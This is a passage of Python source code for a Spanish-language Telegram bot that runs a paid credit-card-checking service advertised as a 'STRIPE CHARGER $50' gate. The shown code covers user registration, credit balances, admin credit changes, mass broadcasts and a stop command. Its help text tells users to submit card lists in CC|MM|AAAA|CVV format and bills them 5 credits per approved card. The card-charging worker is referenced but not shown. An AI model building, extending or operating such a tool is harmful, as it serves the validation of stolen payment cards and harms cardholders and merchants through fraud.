    creado, saldo = registrar_usuario(uid, uname)

    msg = f"👋 ¡Hola {message.from_user.first_name}!\n\n"
    if creado:
        msg += f"🎉 <b>¡Bienvenido! Se te han otorgado {CREDITOS_INICIALES} créditos gratis</b> por registrarte.\n\n"
    msg += f"💰 <b>Tus créditos actuales:</b> {saldo}\n\nUsa el menú para navegar."
    bot.send_message(message.chat.id, msg, parse_mode="HTML", reply_markup=obtener_menu_principal())


@bot.message_handler(commands=["id", "me", "perfil"])
def cmd_mi_perfil(message):
    """Muestra al cliente su ID, su Username y sus créditos actuales."""
    uid = message.from_user.id
    uname = message.from_user.username or "Sin usuario"
    registrar_usuario(uid, message.from_user.username)
    saldo = obtener_saldo(uid)

    texto = (
        "👤 <b>TUS DATOS DE PERFIL</b>\n"
        "─────────────────────────\n"
        f"• <b>Nombre:</b> {message.from_user.first_name}\n"
        f"• <b>Username:</b> @{uname}\n"
        f"• <b>ID de Telegram:</b> <code>{uid}</code>\n"
        f"• <b>Créditos disponibles:</b> <b>{saldo}</b> 💰"
    )
    bot.send_message(message.chat.id, texto, parse_mode="HTML")


@bot.message_handler(commands=["creditos", "credit"])
def cmd_gestion_creditos(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del administrador.")
        return

    partes = message.text.split()
    if len(partes) < 3:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso incorrecto del comando.</b>\n\n"
            "Formatos válidos:\n"
            "• <code>/creditos ID_o_Username +20</code> (para sumar)\n"
            "• <code>/creditos ID_o_Username -10</code> (para restar)\n"
            "• <code>/creditos ID_o_Username 50</code> (establece/suma directa)",
            parse_mode="HTML"
        )
        return

    identificador = partes[1]
    param_cant = partes[2]

    try:
        if param_cant.startswith("+"):
            cantidad = int(param_cant[1:])
        elif param_cant.startswith("-"):
            cantidad = -int(param_cant[1:])
        else:
            cantidad = int(param_cant)
    except ValueError:
        bot.send_message(message.chat.id, "❌ Cantidad inválida. Debe ser un número entero (ej: <code>+20</code> o <code>-10</code>).", parse_mode="HTML")
        return

    exito, resultado = modificar_creditos_por_identificador(identificador, cantidad)
    if not exito:
        bot.send_message(message.chat.id, f"❌ {resultado}", parse_mode="HTML")
        return

    uid_afectado, uname_afectado, nuevo_saldo = resultado
    signo_str = f"+{cantidad}" if cantidad >= 0 else str(cantidad)

    bot.send_message(
        message.chat.id,
        f"✅ <b>CRÉDITOS ACTUALIZADOS CON ÉXITO</b>\n\n"
        f"• <b>Usuario:</b> @{uname_afectado}\n"
        f"• <b>ID:</b> <code>{uid_afectado}</code>\n"
        f"• <b>Modificación:</b> <code>{signo_str}</code> créditos\n"
        f"• <b>Nuevo saldo total:</b> <b>{nuevo_saldo}</b> créditos",
        parse_mode="HTML"
    )

    try:
        bot.send_message(
            int(uid_afectado),
            f"🔔 <b>¡El administrador ha actualizado tus créditos!</b>\n\n"
            f"• <b>Cambio:</b> <code>{signo_str}</code> créditos\n"
            f"• <b>Tu nuevo saldo:</b> <b>{nuevo_saldo}</b> créditos",
            parse_mode="HTML"
        )
    except Exception:
        pass


@bot.message_handler(commands=["anuncio", "broadcast"])
def cmd_anuncio(message):
    if message.from_user.id != PROPIETARIO_ID:
        bot.send_message(message.chat.id, "⛔ Comando exclusivo del propietario.")
        return

    texto_anuncio = ""
    if message.reply_to_message:
        texto_anuncio = message.reply_to_message.text or message.reply_to_message.caption
    else:
        partes = message.text.split(maxsplit=1)
        if len(partes) > 1:
            texto_anuncio = partes[1]

    if not texto_anuncio:
        bot.send_message(
            message.chat.id,
            "⚠️ <b>Uso correcto:</b>\n"
            "• <code>/anuncio Tu mensaje aquí</code>\n"
            "• O responde a un mensaje con <code>/anuncio</code>",
            parse_mode="HTML"
        )
        return

    clientes = cargar_clientes()
    if not clientes:
        bot.send_message(message.chat.id, "❌ No hay usuarios registrados.", parse_mode="HTML")
        return

    enviados = 0
    fallidos = 0

    msg_estado = bot.send_message(message.chat.id, "📢 <b>Enviando anuncio masivo...</b>", parse_mode="HTML")

    for uid in list(clientes.keys()):
        try:
            bot.send_message(
                int(uid),
                f"📢 <b>ANUNCIO DEL ADMINISTRADOR</b>\n\n{texto_anuncio}",
                parse_mode="HTML"
            )
            enviados += 1
            time.sleep(0.05)
        except Exception:
            fallidos += 1

    bot.edit_message_text(
        f"✅ <b>ANUNCIO ENVIADO CON ÉXITO</b>\n\n"
        f"• <b>Entregados:</b> {enviados}\n"
        f"• <b>Fallidos:</b> {fallidos}\n"
        f"• <b>Total en BD:</b> {len(clientes)}",
        chat_id=message.chat.id,
        message_id=msg_estado.message_id,
        parse_mode="HTML"
    )


@bot.message_handler(commands=['stop', 'detener', 'parar'])
def cmd_stop_proceso(message):
    user_id = message.from_user.id
    chat_id = message.chat.id

    with estado_lock:
        if not estado["en_progreso"]:
            bot.send_message(chat_id, "⚠️ No hay ningún proceso en ejecución.")
            return
        estado["detener"] = True
        estado["en_progreso"] = False

    while not cola_tareas.empty():
        try:
            cola_tareas.get_nowait()
            cola_tareas.task_done()
        except queue.Empty:
            break

    bot.send_message(chat_id, "🛑 <b>El proceso ha sido detenido por el usuario.</b>", parse_mode="HTML")
    resumen_texto = generar_resumen_proceso(user_id)
    bot.send_message(chat_id, resumen_texto, parse_mode="HTML")

    notificar_propietario(f"🛑 <b>Proceso detenido manualmente</b> por @{message.from_user.username or 'Anonimo'}")
    notificar_usuarios_en_espera()


@bot.callback_query_handler(func=lambda call: True)
def callback_listener(call):
    chat_id = call.message.chat.id
    user_id = call.from_user.id

    try:
        bot.answer_callback_query(call.id)
    except Exception:
        pass

    if call.data == "btn_check_ccs":
        solicitar_datos_ccs(chat_id, user_id)
    elif call.data == "btn_saldo":
        saldo = obtener_saldo(user_id)
        bot.send_message(chat_id, f"💰 Tienes <b>{saldo}</b> créditos disponibles.", parse_mode="HTML")
    elif call.data == "btn_instrucciones":
        inst = (
            "📖 <b>GUÍA Y SISTEMA DE CRÉDITOS</b>\n\n"
            "💳 <b>Gate Activo:</b> STRIPE CHARGER $50\n"
            "⚡ <b>Velocidad:</b> Ultra rápida por Peticiones HTTP.\n\n"
            "📌 <b>FORMATO ACEPTADO:</b>\n"
            "Puedes enviar una tarjeta o un archivo <code>.txt</code> en formato:\n"
            "<code>CC|MM|AAAA|CVV</code>\n"
            "<i>(Meses 1 a 9 se envían en 1 dígito; 10, 11 y 12 se envían en 2 dígitos)</i>\n\n"
            "💡 <i>Si tus datos no están limpios, usa el botón '📌 Formato Correcto' o entra a @filtro_carbon_bot para ordenarlos automáticamente.</i>\n\n"
            "💰 <b>REGLAS DE COBRO DE CRÉDITOS:</b>\n"
            "• 🎁 <b>Bono de Bienvenida:</b> 40 créditos gratis al registrarte.\n"
            "• ✅ <b>Éxito (SUCCESS):</b> Se cobran <b>5 créditos</b> por cada tarjeta aprobada.\n"
            "• ❌ <b>Fallo (FAIL):</b> Totalmente <b>GRATIS</b> (0 créditos descontados).\n"
            "• ⏳ <b>Expiradas / Formato Inválido:</b> Se descartan automáticamente antes de procesar sin costo.\n\n"
            "🔍 <b>COMANDOS DISPONIBLES:</b>\n"
            "• /id (o /me) ➔ Muestra tu ID, usuario y créditos."
        )
        bot.send_message(chat_id, inst, parse_mode="HTML")
    elif call.data == "btn_avisar":
        with espera_lock:
            usuarios_espera_alerta.add(chat_id)
        bot.send_message(chat_id, "🔔 Te notificaremos cuando el bot esté libre.", parse_mode="HTML")


if __name__ == "__main__":
    threading.Thread(target=worker_principal, daemon=True, name="Worker-HTTP").start()
    print("🤖 Bot de Telegram (STRIPE CHARGER $50) en marcha...")
    bot.infinity_polling(timeout=20, long_polling_timeout=10)
